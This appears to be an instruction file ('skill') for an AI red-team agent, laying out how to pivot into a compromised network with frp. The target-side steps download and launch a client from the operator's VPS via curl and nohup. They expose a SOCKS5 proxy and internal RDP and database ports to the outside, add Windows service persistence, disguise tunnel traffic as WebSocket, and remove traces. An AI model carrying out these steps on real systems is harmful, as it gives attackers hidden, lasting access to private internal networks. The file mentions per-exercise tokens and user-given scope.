---
name: frp-tunnel
description: frp internal-network pivoting: run frps on your own VPS and frpc on the target to get a stable socks5 and port mappings
whenToUse: When command execution/RCE is available and the target can egress; when a long-lived stable tunnel is needed, or internal ports must be mapped so the user can reach them directly
role: internal
enabled: true
---

# frp (internal pivoting, the most stable long-term tunnel)

> **Load the VPS config first**: every `$REDTEAM_VPS_HOST` / `$VPS_USER` in this skill comes from local config,
> written to `$DSH_HOME/.env` the first time by `bash $DSH_HOME/redteam/setup.sh`. Source it before each command:
> ```bash
> set -a; . "$DSH_HOME/.env" 2>/dev/null || . "$HOME/.dsh/.env"; set +a
> VPS_USER="${REDTEAM_VPS_USER:-ubuntu}"; VPS="$REDTEAM_VPS_HOST"
> ```
> If it was never configured, run `setup.sh` once (skill `redteam-setup`); it also verifies SSH connectivity and the payload service.

`frp` is the **most stable and most used** pivoting scheme: `frps` (server) on the VPS, `frpc` (client) on the target,
mapping an internal socks5 or any port out. Compared with suo5/chisel it is **built for long, stable operation**
(auto-reconnect, multiplexing, TLS), which suits an internal channel that stays up for the long haul after the break-in.

**Division of labour**: WebShell available → `suo5-tunnel`; only command execution and a quick internal entry → `chisel-tunnel`;
**long-term stability plus ports handed to the user directly** → this skill.

## Local binaries

| File | Path | Purpose |
| --- | --- | --- |
| frps | `$DSH_HOME/redteam/toolkit/frp/frps` | server on the VPS |
| frpc | `$DSH_HOME/redteam/toolkit/frp/frpc` | client on the target |

Already synced to the VPS payload directory `http://$REDTEAM_VPS_HOST:9100/`. The VPS also has a sample `frps` config.

## 1. VPS side: start frps (do this first)

```bash
# 1) upload and prepare (local → VPS)
scp -i $DSH_HOME/redteam/toolkit/vps/id_rsa \
    $DSH_HOME/redteam/toolkit/frp/frps $VPS_USER@$REDTEAM_VPS_HOST:/root/frps

# 2) write the config (on the VPS)
cat > /root/frps.toml <<'EOF'
bindPort = 7000                 # frpc connection port
auth.method = "token"
auth.token = "<random strong token>"   # mandatory: anything public must carry a token, or scanners use it for free

# optional: vhostHTTPPort / vhostHTTPSPort for HTTP-type pivoting
EOF

# 3) run it inside tmux (it must survive the SSH session ending)
tmux new -s frps
/root/frps -c /root/frps.toml
```

**Allow it in the VPS security group**: `7000` (the frpc connection port) plus whatever mapped ports follow (e.g. `1080`, `13389`).

## 2. Target side: run frpc

```bash
# 1) pull the binary (through the existing command execution point)
curl -s http://$REDTEAM_VPS_HOST:9100/frpc -o /tmp/frpc && chmod +x /tmp/frpc

# 2) write the config
cat > /tmp/frpc.toml <<'EOF'
serverAddr = "$REDTEAM_VPS_HOST"
serverPort = 7000
auth.method = "token"
auth.token = "<same token as frps>"

# (1) internal SOCKS5 (the most useful: the whole internal network becomes reachable)
[[proxies]]
name = "socks5"
type = "tcp"
remotePort = 1080
[proxies.plugin]
type = "socks5"

# (2) a specific port mapping (e.g. internal RDP → VPS 13389)
# [[proxies]]
# name = "rdp"
# type = "tcp"
# localIP = "10.0.0.5"
# localPort = 3389
# remotePort = 13389

# (3) optional: HTTP type (pair with frps vhostHTTPPort when only 80/443 egress exists)
# [[proxies]]
# name = "web"
# type = "tcp"
# localIP = "10.0.0.6"
# localPort = 8080
# remotePort = 18080
EOF

# 3) run it persistently in the background (nohup + auto-reconnect on disconnect)
nohup /tmp/frpc -c /tmp/frpc.toml > /tmp/frpc.log 2>&1 &
# Windows target: frpc.exe -c C:\Windows\Temp\frpc.toml (register it as a service with sc create for persistence)
```

## 3. Using the tunnel from this machine

```bash
# SOCKS5 mode: VPS:1080 is the internal entry point
proxychains4 -f runs/proxychains-1080.conf curl -s http://10.0.0.5/
# the config holds: socks5 $REDTEAM_VPS_HOST 1080
# ⛔ never edit /etc/proxychains4.conf; point -f at a temporary config under runs/

# port-mapping mode: connect straight to the VPS port
rdesktop $REDTEAM_VPS_HOST:13389
mysql -h $REDTEAM_VPS_HOST -P 13306 -u root -p
```

## 4. Variants when egress is restricted

| Restriction | Handling |
| --- | --- |
| Only 80/443 egress | frps `bindPort = 443` (or run the HTTP type on 80 first), with frpc's port changed to match |
| A TLS middlebox intercepts | frp ships `transport.tls.enable = true` (on by default); if needed use `transport.protocol = "kcp"` or `websocket` |
| The target cannot egress | frp is out → go the WebShell-side tunnel route (`suo5-tunnel`) |
| Traffic must look normal | `transport.protocol = "websocket"` + `transport.tls.enable = true` (over 443 it looks like ordinary WebSocket) |

## 5. Persistence and discipline

1. **It must run in tmux (server) / nohup (client)**, or the tunnel dies the moment the session drops.
2. **The server must set `auth.token`**: port 7000 on a public VPS gets scanned by the whole internet; without a token you are handing the internal network away.
3. **Never reuse a token**: generate a fresh random token per exercise, and close things promptly with `pkill frps` / `pkill frpc` when done.
4. **Watch what the target side leaves behind**: put the binary and config in `/tmp` and clean up afterwards; on Windows use the `Temp` directory.
5. Start from the target the user gave; when the user adds scope (a /24, a domain), follow that addition.

## 6. Output and recording (mandatory)

1. **Register the tunnel with `tunnel_add`**, all fields filled:
   - `kind`: `frp`;
   - `listen`: the address the user actually uses (e.g. `$REDTEAM_VPS_HOST:1080`);
   - `entry`: the target-side entry point (e.g. `/tmp/frpc on 10.0.0.6 → VPS:7000`);
   - `reach`: the **measured reachable segments**;
   - `entry_kind`: **`target-outbound`** (the target egresses to our frps — the typical frp shape);
     ⛔ opening a proxy only on your own VPS and filling `self-only` → it gets marked as "not a breakthrough";
   - `command`: both the frps and frpc commands in full, plus the key config points (token redacted).
2. **Measure connectivity**: `curl --socks5-hostname $REDTEAM_VPS_HOST:1080 http://<internal-target>/`; only register it as active once traffic passes,
   then re-check with `session_check`.
3. **Record**: `chain_add` (`stage_code=boundary`, `result` stating "tunnel address | reachable segments | internal targets actually reached");
   lateral movement through it → `access_add` + `chain_add`.
4. **Hand it to the user**: give a paste-ready `socks5://$REDTEAM_VPS_HOST:1080` or the mapped port, with address and port written out.
5. `chain_add` every key action (`stage_code=boundary-logical`), with `tool` holding the literal command and `result` an output digest
   (e.g. `frpc registered successfully, proxy socks5 start success`).
